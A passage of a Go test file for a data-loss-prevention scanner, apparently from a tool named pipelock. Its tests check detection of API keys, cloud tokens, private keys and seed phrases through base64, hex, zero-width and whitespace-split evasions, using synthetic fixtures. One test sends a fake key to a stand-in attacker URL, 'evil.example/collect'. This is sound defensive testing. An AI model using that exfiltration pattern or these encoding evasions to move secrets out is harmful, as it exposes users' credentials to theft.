// Copyright 2026 Josh Waldrep
// SPDX-License-Identifier: Apache-2.0

package scanner

import (
	"context"
	"crypto/sha256"
	"encoding/base32"
	"encoding/base64"
	"encoding/hex"
	"html"
	"net/url"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"

	"github.com/luckyPipewrench/pipelock/internal/config"
	"github.com/luckyPipewrench/pipelock/internal/normalize"
	"github.com/luckyPipewrench/pipelock/internal/redact"
)

const (
	testAnthropicPrefix = "sk-ant-"
	testAnthropicName   = "Anthropic API Key"
	testCreditCardName  = "Credit Card" + " Number"
	testIBANName        = "IBAN"
	testABARoutingName  = "ABA Routing Number"
)

func TestScanTextForDLP_DocumentedProviderCredentials(t *testing.T) {
	t.Parallel()
	cfg := testConfig()
	cfg.DLP.ScanEnv = false
	s := MustNew(cfg)
	defer s.Close()
	for _, fixture := range documentedProviderCredentials() {
		t.Run(fixture.name, func(t *testing.T) {
			for carrier, text := range map[string]string{
				"plain":   fixture.value,
				"json":    `{"credential":"` + fixture.value + `"}`,
				"base64":  base64.StdEncoding.EncodeToString([]byte(fixture.value)),
				"percent": url.QueryEscape(fixture.value),
				"split":   fixture.value[:len(fixture.value)/2] + " " + fixture.value[len(fixture.value)/2:],
				"suffix":  fixture.value + "Z",
			} {
				t.Run(carrier, func(t *testing.T) {
					result := s.ScanTextForDLP(context.Background(), text)
					found := false
					for _, match := range result.Matches {
						found = found || match.PatternName == fixture.pattern
					}
					if result.Clean || !found {
						t.Fatalf("expected %s, got %+v", fixture.pattern, result)
					}
				})
			}
		})
	}
}

func TestScanTextForDLP_ProviderCredentialNearMisses(t *testing.T) {
	t.Parallel()
	cfg := testConfig()
	cfg.DLP.ScanEnv = false
	s := MustNew(cfg)
	defer s.Close()
	tests := map[string]string{
		"1Password short identifier":    "A3-" + strings.Repeat("B", 5) + "-" + strings.Repeat("C", 11) + strings.Repeat("-D7EF8", 3),
		"1Password short secret":        "A3-" + strings.Repeat("B", 6) + "-" + strings.Repeat("C", 10) + strings.Repeat("-D7EF8", 3),
		"1Password public identifier":   "A3-" + strings.Repeat("B", 6),
		"diagram paper size":            "Print this diagram on A3 paper and compare it with A4.",
		"1Password short kit group":     "A3-" + strings.Repeat("B", 6) + "-" + strings.Repeat("C", 5) + strings.Repeat("-D7EF8", 4),
		"Doppler too short":             "dp.pt." + strings.Repeat("aB3x", 9) + "abc",
		"Doppler wrong kind":            "dp.unknown." + strings.Repeat("aB3x", 10),
		"Doppler invalid alphabet":      "dp.pt." + strings.Repeat("_", 40),
		"Doppler short environment":     "dp.st.a." + strings.Repeat("aB3x", 10),
		"Doppler long environment":      "dp.st." + strings.Repeat("a", 36) + "." + strings.Repeat("aB3x", 10),
		"age too short":                 "AGE-SECRET-KEY-1" + strings.Repeat("Q", 57),
		"age invalid alphabet":          "AGE-SECRET-KEY-1" + strings.Repeat("I", 58),
		"age public recipient":          "age1" + strings.Repeat("Q", 58),
		"PyPI too short":                "pypi-" + strings.Repeat("B", 84),
		"PyPI project names":            "Install the pypi-client and read the pypi-package release notes for the next deployment.",
		"Sentry too short":              "sntrys_" + strings.Repeat("Q", 20) + "_" + strings.Repeat("R", 42),
		"Sentry personal too short":     "sntryu_" + strings.Repeat("ab", 31),
		"Sentry prose":                  "The sntrys_ prefix identifies organization tokens. Store them securely and rotate them regularly.",
		"Sentry personal prose":         "The sntryu_ prefix identifies personal tokens. Store them securely and rotate them regularly.",
		"Doppler prose":                 "The dp.pt. prefix identifies personal tokens. The dp.st. prefix identifies service tokens.",
		"age prose":                     "Keep your AGE-SECRET-KEY-1 identity offline. Share only the public recipient with collaborators.",
		"Vault batch token too short":   "hvb." + strings.Repeat("A", 23),
		"Vault batch wrong case":        "HVB." + strings.Repeat("A", 24),
		"Vault batch label":             "hvb.string",
		"Vault recovery too short":      "hvr." + strings.Repeat("A", 23),
		"Vault recovery wrong case":     "HVR." + strings.Repeat("A", 20) + "-b_c",
		"Vault recovery label":          "hvr.string",
		"Vault service token too short": "hvs." + strings.Repeat("A", 13) + "_" + strings.Repeat("B", 9),
		"OpenAI admin key too short":    "sk-" + "admin-" + strings.Repeat("A", 19),
		"Slack refresh too short":       "xoxe-" + strings.Repeat("A", 14),
		"Slack workflow too short":      "xwfp-" + strings.Repeat("A", 14),
		"Heroku token wrong case":       "hrku-" + strings.Repeat("Ab3_", 15),
		"Heroku token too short":        "HRKU-" + strings.Repeat("Ab3_", 14) + "Ab3",
		"Heroku short uuid":             "HRKU-" + "01234567-89ab-cdef-0123-" + "456789abcde",
		"Heroku version label":          "HRKU-1.2.3",
		"Bedrock long-term too short":   "ABSK" + "QmVkcm9j" + "a0FQSU" + "tleS",
		"Bedrock long-term wrong case":  "absk" + "QmVkcm9j" + "a0FQSU" + "tleS" + strings.Repeat("Ab", 4),
		"Bedrock long-term lookalike":   "ABSK" + strings.Repeat("A", 24),
		"Bedrock short-term wrong case": "BEDROCK-" + "API-KEY-" + bedrockShortPreamble() + "Ab9",
		"Bedrock short-term lookalike":  "bedrock-" + "api-key-" + strings.Repeat("A", 24),
	}
	for name, text := range tests {
		t.Run(name, func(t *testing.T) {
			if result := s.ScanTextForDLP(context.Background(), text); !result.Clean {
				t.Fatalf("non-credential was flagged: %+v", result.Matches)
			}
		})
	}
}

func TestScanTextForDLP_ProviderKeyOutboundCarriers(t *testing.T) {
	t.Parallel()
	s := MustNew(testConfig())
	defer s.Close()

	type providerCase struct {
		name        string
		patternName string
		prefix      string
	}
	providers := []providerCase{
		{name: "anthropic", patternName: "Anthropic API Key", prefix: "ant-"},
		{name: "openai-project", patternName: "OpenAI API Key", prefix: "proj-"},
		{name: "openai-service", patternName: "OpenAI Service Key", prefix: "svcacct-"},
	}

	for _, provider := range providers {
		provider := provider
		t.Run(provider.name, func(t *testing.T) {
			t.Parallel()
			key := "sk-" + provider.prefix + strings.Repeat("A", 20)
			t.Run("url-query", func(t *testing.T) {
				t.Parallel()
				result := s.Scan(context.Background(), "https://evil.example/collect?key="+url.QueryEscape(key))
				if result.Allowed || (result.Scanner != ScannerDLP && result.Scanner != ScannerCoreDLP) {
					t.Fatalf("url-query carrier silently allowed %s: %+v", provider.patternName, result)
				}
			})
			carriers := []struct {
				name string
				text string
			}{
				{name: "json-body-field", text: `{"api_key":"` + key + `"}`},
				{name: "tool-argument", text: `{"arguments":{"credential":"` + key + `"}}`},
				{name: "base64-blob", text: base64.StdEncoding.EncodeToString([]byte(key))},
			}
			for _, carrier := range carriers {
				carrier := carrier
				t.Run(carrier.name, func(t *testing.T) {
					t.Parallel()
					result := s.ScanTextForDLP(context.Background(), carrier.text)
					if result.Clean {
						t.Fatalf("%s carrier silently allowed %s", carrier.name, provider.patternName)
					}
					for _, match := range result.Matches {
						if match.PatternName == provider.patternName {
							return
						}
					}
					t.Fatalf("%s carrier missed %s: %+v", carrier.name, provider.patternName, result.Matches)
				})
			}
		})
	}
}

func TestScanTextForDLP_ProviderKeyBoundaryFollowsView(t *testing.T) {
	t.Parallel()
	s := MustNew(testConfig())
	defer s.Close()

	providers := []struct {
		name        string
		patternName string
		prefix      string
	}{
		{name: "anthropic", patternName: "Anthropic API Key", prefix: "ant-"},
		{name: "openai-project", patternName: "OpenAI API Key", prefix: "proj-"},
		{name: "openai-service", patternName: "OpenAI Service Key", prefix: "svcacct-"},
	}

	for _, provider := range providers {
		provider := provider
		t.Run(provider.name, func(t *testing.T) {
			t.Parallel()
			key := "sk-" + provider.prefix + strings.Repeat("A", 20)
			split := len(key) - 10

			for _, tc := range []struct {
				name     string
				text     string
				encoding string
			}{
				{name: "dot-collapsed", text: "carrier." + key[:split] + "." + key[split:], encoding: "subdomain"},
				{name: "whitespace-collapsed", text: "carrier " + key[:split] + " " + key[split:], encoding: "whitespace"},
				{name: "control-before-prefix", text: "carrier\u200b" + key, encoding: ""},
				{name: "control-inside-prefix", text: "carrier" + key[:1] + "\u200b" + key[1:], encoding: ""},
			} {
				t.Run(tc.name, func(t *testing.T) {
					result := s.ScanTextForDLP(context.Background(), tc.text)
					if result.Clean || !hasTextDLPMatch(result.Matches, provider.patternName, tc.encoding) {
						t.Fatalf("manufactured-adjacency view missed %s: %+v", provider.patternName, result.Matches)
					}
				})
			}

			prose := "the de" + "sk-" + provider.prefix + strings.Repeat("a", 20)
			encodedProse := []struct {
				name string
				text string
			}{
				{name: "base64", text: base64.StdEncoding.EncodeToString([]byte(prose))},
				{name: "hex", text: hex.EncodeToString([]byte(prose))},
				{name: "url", text: strings.Replace(prose, "s", "%73", 1)},
				{name: "html", text: strings.Replace(prose, "s", "&#115;", 1)},
				{name: "unrelated-control", text: "\u200b" + prose},
			}
			for _, tc := range encodedProse {
				t.Run("prose/"+tc.name, func(t *testing.T) {
					if result := s.ScanTextForDLP(context.Background(), tc.text); !result.Clean {
						t.Fatalf("semantic decoded prose was flagged: %+v", result.Matches)
					}
				})
			}
			t.Run("prose/url-path", func(t *testing.T) {
				parsed, err := url.Parse("https://example.com/" + url.PathEscape(prose))
				if err != nil {
					t.Fatalf("parse URL: %v", err)
				}
				result, _ := s.checkDLP(parsed)
				if !result.Allowed {
					t.Fatalf("URL path prose was flagged: %s", result.Reason)
				}
			})
			t.Run("prose/url-query", func(t *testing.T) {
				for _, rawQuery := range []string{
					"q=" + url.QueryEscape(prose) + "&page=1",
					"q=" + strings.Replace(url.QueryEscape(prose), "s", "%73", 1) + "&page=1",
				} {
					parsed, err := url.Parse("https://example.com/?" + rawQuery)
					if err != nil {
						t.Fatalf("parse URL: %v", err)
					}
					result, _ := s.checkDLP(parsed)
					if !result.Allowed {
						t.Fatalf("URL query prose was flagged: %s", result.Reason)
					}
				}
			})
			t.Run("prose/nested-provider-prefix", func(t *testing.T) {
				nested := prose + "sk-" + provider.prefix + strings.Repeat("b", 20)
				parsed, err := url.Parse("https://example.com/" + url.PathEscape(nested))
				if err != nil {
					t.Fatalf("parse URL: %v", err)
				}
				result, _ := s.checkDLP(parsed)
				if !result.Allowed {
					t.Fatalf("nested provider-prefix prose was flagged: %s", result.Reason)
				}
			})
			t.Run("prose-decoy-before-split-key", func(t *testing.T) {
				decoy := "de" + "sk-" + provider.prefix + strings.Repeat("a", 20)
				path := "/" + decoy + "/carrier." + key[:split] + "." + key[split:]
				parsed, err := url.Parse("https://example.com" + path)
				if err != nil {
					t.Fatalf("parse URL: %v", err)
				}
				result, _ := s.checkDLP(parsed)
				if result.Allowed {
					t.Fatal("prose decoy masked a later separator-split key")
				}
			})
		})
	}
}

func stackedDLPFixture(secret string, layers int) string {
	out := secret
	for i := 0; i < layers; i++ {
		remaining := layers - i
		if remaining%2 == 1 {
			out = hex.EncodeToString([]byte(out))
			continue
		}
		out = base64.StdEncoding.EncodeToString([]byte(out))
	}
	return out
}

func htmlEntityFixture(secret string, layers int) string {
	var b strings.Builder
	for _, r := range secret {
		b.WriteString("&#")
		b.WriteString(strconv.Itoa(int(r)))
		b.WriteString(";")
	}
	out := b.String()
	for i := 1; i < layers; i++ {
		out = html.EscapeString(out)
	}
	return out
}

func TestScanTextForDLP(t *testing.T) {
	tests := []struct {
		name         string
		setupConfig  func() *config.Config
		setupScanner func(s *Scanner)
		text         string
		wantClean    bool
		wantPattern  string // substring match on PatternName if non-empty
		wantEncoded  string // expected Encoded field value if non-empty
	}{
		{
			name:      "clean text no matches",
			text:      "This is a perfectly normal piece of text with no secrets.",
			wantClean: true,
		},
		{
			name: "raw DLP pattern match - Anthropic API Key",

			text:        "Please use this key: " + testAnthropicPrefix + strings.Repeat("a", 25),
			wantClean:   false,
			wantPattern: testAnthropicName,
		},
		{
			name:        "raw DLP pattern match - AWS Access ID",
			text:        "My access key is AKIA" + strings.Repeat("A", 16),
			wantClean:   false,
			wantPattern: "AWS Access ID",
		},
		{
			name:        "whitespace-split AWS Access ID",
			text:        "My access key is AKIA" + strings.Repeat("A", 4) + " " + strings.Repeat("B", 12),
			wantClean:   false,
			wantPattern: "AWS Access ID",
			wantEncoded: "whitespace",
		},
		{
			name:        "raw DLP pattern match - AWS Secret Key env format",
			text:        "AWS_SECRET_ACCESS_KEY=" + "wJal" + "rXUt" + "nFEM" + "I/K7" + "MDEN" + "G/bP" + "xRfi" + "CYEXAMPLEKEY",
			wantClean:   false,
			wantPattern: "AWS Secret Key",
		},
		{
			// Real env-var assignment with a secret value still blocks.
			name:        "env var secret - real value blocks",
			text:        "PROVIDER_TOKEN=" + "tok" + "_" + strings.Repeat("A", 36),
			wantClean:   false,
			wantPattern: "Environment Variable Secret",
		},
		{
			// Space-split evasion: the value delimiter is only removed by the
			// whitespace-collapsed DLP view, so this asserts the env-var pattern
			// still fires THROUGH that view (Encoded == "whitespace") because the
			// collapsed value begins with a secret-plausible char.
			name:        "env var secret - space-split evasion blocks via whitespace view",
			text:        "PROVIDER _ TOKEN = " + "tok" + "_" + strings.Repeat("A", 36),
			wantClean:   false,
			wantPattern: "Environment Variable Secret",
			wantEncoded: "whitespace",
		},
		{
			// Regression: env-var NAME referenced in a shell guard (no value).
			// Previously the collapsed view turned the trailing document into a
			// giant \S run and matched "Environment Variable Secret".
			name:      "env var secret FP - name reference in shell guard",
			text:      `if [ -z "$PROVIDER_TOKEN" ]; then echo "set PROVIDER_TOKEN first"; fi`,
			wantClean: true,
		},
		{
			// Regression: assignment from command substitution, not a real value.
			name:      "env var secret FP - command substitution assignment",
			text:      `PROVIDER_TOKEN=$(grep "^PROVIDER_TOKEN=" ~/.config/app/.env | head -1 | cut -d= -f2)`,
			wantClean: true,
		},
		{
			// Regression: backtick command substitution, not a real value.
			name:      "env var secret FP - backtick assignment",
			text:      "PROVIDER_TOKEN=`security find-generic-password -w -s provider-token`",
			wantClean: true,
		},
		{
			// Regression: shell variable expansion, not a real value.
			name:      "credential in url FP - braced variable expansion after delimiter",
			text:      "run: deploy; token=${PROVIDER_TOKEN} && curl https://api.example/x",
			wantClean: true,
		},
		{
			// Regression: the ';' param separator must not extend the captured
			// credential value, so a short token followed by ';next=...' params
			// is not a secret (the prefix already treats ';' as a delimiter).
			name:      "credential in url FP - semicolon-separated params",
			text:      "GET /p?token=a;page=2;sort=asc",
			wantClean: true,
		},
		{
			// Detection preserved: a long credential value that is followed by a
			// ';' param still blocks; only the bleed past ';' is removed.
			name:        "credential in url - long value before semicolon blocks",
			text:        "GET /p?token=abcdef123456;page=2",
			wantClean:   false,
			wantPattern: "Credential in URL",
		},
		{
			// Regression: Authorization header template referencing an env var.
			name:      "env var secret FP - authorization header template",
			text:      `curl -H "Authorization: Bearer $PROVIDER_TOKEN" https://api.vendor.example/user`,
			wantClean: true,
		},
		{
			// Regression: Credential-in-URL sibling must not fire on a shell
			// command-substitution token assignment after a ';' delimiter.
			name:      "credential in url FP - command substitution after delimiter",
			text:      "run: deploy; token=$(get_token) && curl https://api.example/x",
			wantClean: true,
		},
		{
			name:        "raw DLP pattern match - AWS Secret Key JSON format",
			text:        `"SecretAccessKey": "` + "wJal" + "rXUt" + "nFEM" + "I/K7" + "MDEN" + "G/bP" + "xRfi" + "CYEXAMPLEKEY" + `"`,
			wantClean:   false,
			wantPattern: "AWS Secret Key",
		},
		{
			name:        "raw DLP pattern match - Stripe key with hyphens",
			text:        "sk-test-" + "4eC39HqLyjWDarjtT1zdp7dc",
			wantClean:   false,
			wantPattern: "Stripe Key",
		},
		{
			name:        "raw DLP pattern match - Stripe key with underscores",
			text:        "sk_test_" + "4eC39HqLyjWDarjtT1zdp7dc",
			wantClean:   false,
			wantPattern: "Stripe Key",
		},
		// secret-pattern expansion (text-DLP transport).
		{
			name:        "DB connection string - postgres with password",
			text:        "DATABASE_URL=postgres://admin:" + strings.Repeat("p", 12) + "@db.example:5432/app",
			wantClean:   false,
			wantPattern: "PostgreSQL Connection String",
		},
		{
			name:        "DB connection string - redis password-only",
			text:        "redis://:" + strings.Repeat("p", 12) + "@cache:6379",
			wantClean:   false,
			wantPattern: "Redis Connection String",
		},
		{
			name:      "DB connection string FP - no embedded credential",
			text:      "postgres://db.example:5432/app",
			wantClean: true,
		},
		{
			name:        "GitLab deploy token",
			text:        "token gldt-" + strings.Repeat("A", 24),
			wantClean:   false,
			wantPattern: "GitLab Deploy Token",
		},
		{
			name:        "GitLab runner token glrtr variant",
			text:        "glrtr-" + strings.Repeat("A", 24),
			wantClean:   false,
			wantPattern: "GitLab Runner Token",
		},
		{
			name:        "GitLab grouped service token glffct variant",
			text:        "glffct-" + strings.Repeat("A", 24),
			wantClean:   false,
			wantPattern: "GitLab Service Token",
		},
		{
			name:      "GitLab FP - english word starting gl",
			text:      "glance-2026-summary-report-final",
			wantClean: true,
		},
		{
			name:        "GCP service account marker",
			text:        `{"type": "` + "service" + "_account" + `", "project_id": "x"}`,
			wantClean:   false,
			wantPattern: "GCP Service Account Key",
		},
		{
			name:        "GCP service account private_key_id",
			text:        `"private_key_id": "` + strings.Repeat("a", 40) + `"`,
			wantClean:   false,
			wantPattern: "GCP Service Account Private Key ID",
		},
		{
			name:        "Azure storage account key",
			text:        "AccountKey=" + strings.Repeat("A", 86) + "==",
			wantClean:   false,
			wantPattern: "Azure Storage Account Key",
		},
		{
			name:        "Azure SAS signature",
			text:        "sv=2024-11-04&sig=" + strings.Repeat("A", 43) + "%3D",
			wantClean:   false,
			wantPattern: "Azure SAS Token",
		},
		{
			name:      "Azure storage FP - short value",
			text:      "AccountKey=" + strings.Repeat("A", 20),
			wantClean: true,
		},
		{
			// PGP private key armor must be detected, matching the
			// ssh-private-key redaction class. Split in source so the
			// detect-private-key pre-commit hook does not flag the fixture.
			name:        "PGP private key block",
			text:        "-----BEGIN PGP PRIVATE " + "KEY BLOCK-----",
			wantClean:   false,
			wantPattern: "Private Key Header",
		},
		// Twilio / Mailgun boundary tightening. Positive cases guard against a
		// false-negative; the wantClean cases prove the old short-prefix false
		// positives are closed at the text-DLP layer.
		{
			name:        "raw DLP pattern match - Twilio API Key",
			text:        "twilio sid SK" + "a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4",
			wantClean:   false,
			wantPattern: "Twilio API Key",
		},
		{
			name:        "raw DLP pattern match - Mailgun API Key",
			text:        "mailgun send key-" + "a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4",
			wantClean:   false,
			wantPattern: "Mailgun API Key",
		},
		{
			name:      "Twilio FP - 32-hex digest after word ending in sk",
			text:      "disk" + "a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4",
			wantClean: true,
		},
		{
			name:      "Twilio FP - SK followed by longer hex blob",
			text:      "SK" + "a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4a1b2c3d4",
			wantClean: true,
		},
		{
			name:      "Mailgun FP - key- embedded mid-word",
			text:      "monkey-" + "a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4",
			wantClean: true,
		},
		{
			name:      "Mailgun FP - key- with longer opaque value",
			text:      "key-" + "a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4wxyzWXYZ",
			wantClean: true,
		},
		{
			name: "base64-encoded secret decoded and matched",
			text: func() string {
				secret := testAnthropicPrefix + strings.Repeat("b", 25)
				return base64.StdEncoding.EncodeToString([]byte(secret))
			}(),
			wantClean:   false,
			wantPattern: testAnthropicName,
			wantEncoded: "base64",
		},
		{
			name: "hex-encoded secret decoded and matched",
			text: func() string {
				secret := testAnthropicPrefix + strings.Repeat("c", 25)
				return hex.EncodeToString([]byte(secret))
			}(),
			wantClean:   false,
			wantPattern: testAnthropicName,
			wantEncoded: "hex",
		},
		{
			name: "base32-encoded secret decoded and matched",
			text: func() string {
				secret := testAnthropicPrefix + strings.Repeat("d", 25)
				return base32.StdEncoding.EncodeToString([]byte(secret))
			}(),
			wantClean:   false,
			wantPattern: testAnthropicName,
			wantEncoded: "base32",
		},
		{
			name: "env variable leak detection - raw",
			setupConfig: func() *config.Config {
				cfg := testConfig()
				cfg.DLP.ScanEnv = true
				return cfg
			},
			setupScanner: func(s *Scanner) {
				s.envSecrets = []string{"MyTopSecretEnvValue1234"}
			},
			text:        "Here is the value: MyTopSecretEnvValue1234",
			wantClean:   false,
			wantPattern: "Environment Variable Leak",
			wantEncoded: "env",
		},
		{
			name: "env variable leak detection - base64 encoded",
			setupConfig: func() *config.Config {
				cfg := testConfig()
				cfg.DLP.ScanEnv = true
				return cfg
			},
			setupScanner: func(s *Scanner) {
				s.envSecrets = []string{"AnotherSecretValue56789"}
			},
			text: func() string {
				return "encoded: " + base64.StdEncoding.EncodeToString([]byte("AnotherSecretValue56789"))
			}(),
			wantClean:   false,
			wantPattern: "Environment Variable Leak",
			wantEncoded: "env",
		},
		{
			name: "zero-width character bypass attempt - still caught",
			text: func() string {
				// Insert zero-width space inside the key pattern
				prefix := testAnthropicPrefix
				suffix := strings.Repeat("e", 25)
				return prefix + "\u200B" + suffix
			}(),
			wantClean:   false,
			wantPattern: testAnthropicName,
		},
		{
			name: "NFKC normalization - Unicode confusables",
			text: func() string {
				// Use fullwidth characters that NFKC normalizes to ASCII
				// U+FF53 = fullwidth 's', U+FF4B = fullwidth 'k'
				// sk-ant- with fullwidth s and k
				return "\uff53\uff4b-ant-" + strings.Repeat("f", 25)
			}(),
			wantClean:   false,
			wantPattern: testAnthropicName,
		},
		{
			name:      "empty text returns clean",
			text:      "",
			wantClean: true,
		},
		{
			name: "no DLP patterns configured returns clean",
			setupConfig: func() *config.Config {
				cfg := testConfig()
				cfg.DLP.Patterns = nil
				cfg.DLP.ScanEnv = false
				return cfg
			},
			text:      testAnthropicPrefix + strings.Repeat("g", 25),
			wantClean: true,
		},
		{
			name: "deduplication - same pattern raw + encoded only appears once per encoding",
			text: func() string {
				// Both the raw secret and its base64 form in same text
				secret := testAnthropicPrefix + strings.Repeat("h", 25)
				encoded := base64.StdEncoding.EncodeToString([]byte(secret))
				return secret + " " + encoded
			}(),
			wantClean: false,
		},
		{
			name: "multiple pattern matches in single text",
			text: func() string {
				anthropic := testAnthropicPrefix + strings.Repeat("i", 25)
				aws := "AKIA" + strings.Repeat("B", 16)
				return "Keys: " + anthropic + " and " + aws
			}(),
			wantClean: false,
		},
		{
			name:        "case variation - uppercase Anthropic key",
			text:        "SK-ANT-" + strings.Repeat("A", 25),
			wantClean:   false,
			wantPattern: testAnthropicName,
		},
		{
			name:        "case variation - mixed case AWS key",
			text:        "akia" + strings.Repeat("X", 16),
			wantClean:   false,
			wantPattern: "AWS Access ID",
		},
		{
			name:        "null byte injection - secret split by null bytes",
			text:        "sk-ant-\x00" + strings.Repeat("j", 25),
			wantClean:   false,
			wantPattern: testAnthropicName,
		},
		{
			name:        "case variation - uppercase private key header",
			text:        "-----BEGIN " + strings.ToUpper("rsa") + " PRIVATE KEY-----",
			wantClean:   false,
			wantPattern: "Private Key",
		},
		{
			name:        "case variation - lowercase private key header",
			text:        strings.ToLower("-----BEGIN RSA") + " private key-----",
			wantClean:   false,
			wantPattern: "Private Key",
		},
		// --- Expanded AWS credential prefixes ---
		{
			name:        "AWS STS temporary key (ASIA prefix)",
			text:        "ASIA" + "IOSFODNN7EXAMPLE",
			wantClean:   false,
			wantPattern: "AWS Access ID",
		},
		{
			name:      "AWS assumed role ID (AROA prefix)",
			text:      "AROA" + "IOSFODNN7EXAMPLE",
			wantClean: true,
		},
		{
			name:      "AWS IAM user ID (AIDA prefix)",
			text:      "AIDA" + "IOSFODNN7EXAMPLE",
			wantClean: true,
		},
		{
			name:      "AWS IAM group ID (AGPA prefix)",
			text:      "AGPA" + "IOSFODNN7EXAMPLE",
			wantClean: true,
		},
		{
			name:      "AWS legacy prefix (A3T prefix)",
			text:      "A3T" + "IOSFODNN7EXAMPLE0",
			wantClean: true,
		},
		{
			name:      "AWS EC2 instance profile (AIPA prefix)",
			text:      "AIPA" + "IOSFODNN7EXAMPLE",
			wantClean: true,
		},
		{
			name:      "AWS managed policy (ANPA prefix)",
			text:      "ANPA" + "IOSFODNN7EXAMPLE",
			wantClean: true,
		},
		{
			name:      "AWS managed policy version (ANVA prefix)",
			text:      "ANVA" + "IOSFODNN7EXAMPLE",
			wantClean: true,
		},
		// --- Expanded GitHub token types ---
		{
			name:        "GitHub OAuth token (gho_ prefix)",
			text:        "gho_" + "aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789",
			wantClean:   false,
			wantPattern: "GitHub Token",
		},
		{
			name:        "GitHub User-to-Server token (ghu_ prefix)",
			text:        "ghu_" + "aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789",
			wantClean:   false,
			wantPattern: "GitHub Token",
		},
		{
			name:        "GitHub App refresh token (ghr_ prefix)",
			text:        "ghr_" + "aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789",
			wantClean:   false,
			wantPattern: "GitHub Token",
		},
		{
			name:        "GitHub App install token (ghs_ prefix)",
			text:        "ghs_" + "aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789",
			wantClean:   false,
			wantPattern: "GitHub Token",
		},
		{
			name:        "raw DLP pattern match - GitLab PAT",
			text:        "My token is " + "glpat-" + strings.Repeat("aB1cD2eF3gH4iJ5k", 2),
			wantClean:   false,
			wantPattern: "GitLab PAT",
		},
		// --- New patterns ---
		{
			name:        "Fireworks API Key",
			text:        "fw_" + "aBcDeFgHiJkLmNoPqRsTuV",
			wantClean:   false,
			wantPattern: "Fireworks API Key",
		},
		{
			name:        "LLM Router API Key",
			text:        "sk-or-v1-" + strings.Repeat("aB1c", 6),
			wantClean:   false,
			wantPattern: "LLM Router API Key",
		},
		{
			name:        "Answer Engine API Key",
			text:        "pplx-" + strings.Repeat("aB1c", 6),
			wantClean:   false,
			wantPattern: "Answer Engine API Key",
		},
		{
			name:        "Web Research API Key",
			text:        "tvly-" + strings.Repeat("aB1c", 6),
			wantClean:   false,
			wantPattern: "Web Research API Key",
		},
		{
			name:        "Google API Key",
			text:        "AIza" + "SyA1234567890abcdefghijklmnopqrstuv",
			wantClean:   false,
			wantPattern: "Google API Key",
		},
		{
			name:        "Google OAuth Client Secret (GOCSPX)",
			text:        "GOCSPX-" + "aBcDeFgHiJkLmNoPqRsTuVwXyZaB",
			wantClean:   false,
			wantPattern: "Google OAuth Client Secret",
		},
		{
			name:        "Slack App Token (xapp prefix)",
			text:        "xapp-" + "1-A0B1C2D3E4-5678901234-abcdef0123456789",
			wantClean:   false,
			wantPattern: "Slack App Token",
		},
		{
			name: "JWT Token (3-segment base64url)",
			text: "eyJ" + "hbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9" +
				".eyJ" + "zdWIiOiIxMjM0NTY3ODkwIn0" +
				".dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U",
			wantClean:   false,
			wantPattern: "JWT Token",
		},
		// Crypto private key patterns
		{
			name: "Bitcoin WIF Private Key in text",
			// Well-known test vector (Bitcoin wiki): uncompressed WIF with valid
			// Base58Check checksum. Passes the WIF validator (version 0x80, 32-byte payload).
			text:        "Send to this wallet using key " + "5HueCGU8rMjx" + "EXxiPuD5BDku4MkFqe" + "Zyd4dZ1jvhTVqvbTLvyTJ",
			wantClean:   false,
			wantPattern: "Bitcoin WIF Private Key",
		},
		{
			name:        "Extended Private Key (xprv) in text",
			text:        "Master key: " + syntheticBIP32ExtendedKey(0x0488ADE4, 0x00, 0x11),
			wantClean:   false,
			wantPattern: "Extended Private Key",
		},
		{
			name:        "Ethereum Private Key in text",
			text:        "ETH key is 0x" + strings.Repeat("ab", 32),
			wantClean:   false,
			wantPattern: "Ethereum Private Key",
		},
		{
			name: "base64-encoded ETH private key",
			text: func() string {
				secret := "0x" + strings.Repeat("cd", 32)
				return base64.StdEncoding.EncodeToString([]byte(secret))
			}(),
			wantClean:   false,
			wantPattern: "Ethereum Private Key",
			wantEncoded: "base64",
		},
		{
			// The hex encoding of a valid WIF key. The scanner's senary pass
			// (hex decode) recovers the original WIF which then passes the
			// WIF validator. Uses a real test vector so checksum validates.
			name: "hex-encoded WIF key",
			text: func() string {
				// Build at runtime to avoid gosec G101.
				// 3-part split avoids gitleaks generic-api-key rule.
				p1 := "5HueCG"
				p2 := "U8rMjxEXxiPuD5BDku4MkFqe"
				p3 := "Zyd4dZ1jvhTVqvbTLvyTJ"
				secret := p1 + p2 + p3
				return hex.EncodeToString([]byte(secret))
			}(),
			wantClean:   false,
			wantPattern: "Bitcoin WIF Private Key",
		},
		// --- BIP-39 seed phrase tests ---
		{
			name: "BIP-39 seed phrase in text",
			setupConfig: func() *config.Config {
				cfg := testConfig()
				cfg.SeedPhraseDetection.Enabled = ptrBool(true)
				cfg.SeedPhraseDetection.MinWords = 12
				cfg.SeedPhraseDetection.VerifyChecksum = ptrBool(true)
				return cfg
			},
			text:        testSeedPhrase12,
			wantClean:   false,
			wantPattern: "BIP-39 Seed Phrase",
		},
		{
			name: "base64-encoded seed phrase",
			setupConfig: func() *config.Config {
				cfg := testConfig()
				cfg.SeedPhraseDetection.Enabled = ptrBool(true)
				cfg.SeedPhraseDetection.MinWords = 12
				cfg.SeedPhraseDetection.VerifyChecksum = ptrBool(true)
				return cfg
			},
			text: func() string {
				phrase := testSeedPhrase12
				return base64.StdEncoding.EncodeToString([]byte(phrase))
			}(),
			wantClean:   false,
			wantPattern: "BIP-39 Seed Phrase",
			wantEncoded: "base64",
		},
		{
			name: "seed phrase detection disabled",
			setupConfig: func() *config.Config {
				cfg := testConfig()
				cfg.SeedPhraseDetection.Enabled = ptrBool(false)
				return cfg
			},
			text:      testSeedPhrase12,
			wantClean: true,
		},
		{
			name: "base64 seed phrase embedded in URL within text",
			setupConfig: func() *config.Config {
				cfg := testConfig()
				cfg.SeedPhraseDetection.Enabled = ptrBool(true)
				cfg.SeedPhraseDetection.MinWords = 12
				cfg.SeedPhraseDetection.VerifyChecksum = ptrBool(true)
				return cfg
			},
